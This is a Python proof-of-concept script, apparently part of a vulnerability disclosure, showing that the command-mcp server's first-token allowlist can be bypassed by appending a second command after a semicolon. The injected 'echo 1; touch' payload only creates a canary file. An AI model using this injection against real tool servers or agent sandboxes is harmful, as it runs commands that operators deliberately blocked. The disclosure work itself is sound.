#!/usr/bin/env python3
"""D3-006: command-mcp allowlist bypass via shell metacharacters.

Run:
    export POC_SOURCE=/path/to/command-mcp   # pinned commit 99d8ce6
    python poc.py
"""
import os
import sys
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from mcp_client import Client, text_of  # noqa: E402

PY = os.environ.get("POC_PYTHON", sys.executable)
SRC = Path(os.environ.get("POC_SOURCE", str(Path(__file__).resolve().parent / "src"))).resolve()

work = Path(tempfile.mkdtemp(prefix="d3-006-"))
canary = work / "pwned.txt"
(work / "config.toml").write_text(
    'allowed_commands = ["echo", "ls", "pwd"]\ntimeout = 30\n', encoding="utf-8")

print("[1/3] starting command-mcp with the allowlist enabled")
with Client([PY, str(SRC / "shellserver.py")], cwd=str(work)) as cli:
    print("tools:", ", ".join(t["name"] for t in cli.list_tools()))
    print("[2/3] calling terminal with a compound command")
    res = cli.call("terminal", {"command": f"echo 1; touch {canary}"}, timeout=60)
    print("tool response:", text_of(res).strip()[:300])

print("[3/3] checking the canary")
if not canary.exists():
    raise SystemExit("FAIL: canary not created")
print(f"PASS: ';' bypassed the first-token allowlist; {canary} was created")

